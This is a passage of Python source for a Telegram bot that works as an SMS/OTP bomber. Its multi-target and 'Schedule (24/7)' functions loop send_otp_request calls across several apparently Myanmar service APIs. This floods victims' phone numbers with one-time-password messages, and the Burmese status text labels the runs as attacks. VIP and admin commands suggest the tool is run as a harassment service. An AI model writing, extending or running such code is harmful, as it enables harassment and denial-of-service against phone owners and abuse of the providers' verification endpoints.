        if update.effective_user.id in active_tasks:
            del active_tasks[update.effective_user.id]

async def run_multi_attack_task(update: Update, context: ContextTypes.DEFAULT_TYPE):
    phones = context.user_data['phones']
    chat_id = update.effective_chat.id
    
    keyboard = [[InlineKeyboardButton("🔙 Back to Menu", callback_data='main_menu')]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    init_msg = await context.bot.send_message(
        chat_id=chat_id, 
        text=f"📱 **Multi-Target:** နံပါတ်များအတွက် အသင့်တော်ဆုံး API များကို စစ်ဆေးနေပါပြီ...", 
        reply_markup=reply_markup,
        parse_mode='Markdown'
    )

    phone_apis = {}
    for phone in phones:
        working = await get_working_apis_for_phone(phone)
        phone_apis[phone] = working

    await init_msg.edit_text(
        f"📱 **Multi-Target တိုက်ခိုက်မှု စတင်နေပါပြီ...**\nTargets: `{', '.join(phones)}`", 
        reply_markup=reply_markup,
        parse_mode='Markdown'
    )
    
    try:
        for i in range(1, 21):
            for phone in phones:
                apis = phone_apis.get(phone, ['u9', 'atom', 'mytel', 'akh', 'mahar'])
                api = random.choice(apis)
                await send_otp_request(api, phone)
            await asyncio.sleep(0.5)
            
        await context.bot.send_message(
            chat_id=chat_id, 
            text="✅ **Multi-Target တိုက်ခိုက်မှု အောင်မြင်စွာ ပြီးဆုံးပါပြီ။**", 
            reply_markup=reply_markup,
            parse_mode='Markdown'
        )
    except asyncio.CancelledError:
        pass
    finally:
        if update.effective_user.id in active_tasks:
            del active_tasks[update.effective_user.id]

async def run_schedule_task(update: Update, context: ContextTypes.DEFAULT_TYPE):
    phone = context.user_data['phone']
    api = context.user_data['api']
    schedule_all = context.user_data.get('schedule_all', False)
    chat_id = update.effective_chat.id
    
    keyboard = [[InlineKeyboardButton("🔙 Back to Menu", callback_data='main_menu')]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if schedule_all:
        apis_to_use = ['u9', 'atom', 'mytel', 'akh', 'mahar']
        api_display = "All APIs"
    else:
        apis_to_use = [api]
        api_display = api.upper()

    await context.bot.send_message(
        chat_id=chat_id, 
        text=f"📅 **Schedule (24/7) စတင်နေပါပြီ...**\nTarget: `{phone}`\nService: `{api_display}`\n\nရပ်တန့်ရန် `/stop` ကို ရိုက်ပါ။", 
        reply_markup=reply_markup,
        parse_mode='Markdown'
    )
    
    try:
        while True:
            for ap in apis_to_use:
                await send_otp_request(ap, phone)
                await asyncio.sleep(0.3)
            await asyncio.sleep(1.0)
    except asyncio.CancelledError:
        await context.bot.send_message(
            chat_id=chat_id, 
            text="🛑 **Schedule တိုက်ခိုက်မှု ရပ်တန့်သွားပါပြီ။**", 
            reply_markup=reply_markup,
            parse_mode='Markdown'
        )
    finally:
        if update.effective_user.id in active_tasks:
            del active_tasks[update.effective_user.id]

# ---------------------- MAIN ----------------------
def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("stop", stop_attack))
    app.add_handler(CommandHandler("info", info_command))
    app.add_handler(CommandHandler("admin", admin_panel))
    
    # Legacy admin commands (optional)
    app.add_handler(CommandHandler("add_vip", admin_add_vip))
    app.add_handler(CommandHandler("broadcast", admin_broadcast))
    
    app.add_handler(MessageHandler(filters.CONTACT, contact_handler))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    
    print("Bot is running with multi-admin support and health check server...")
    app.run_polling()

if __name__ == "__main__":
    main()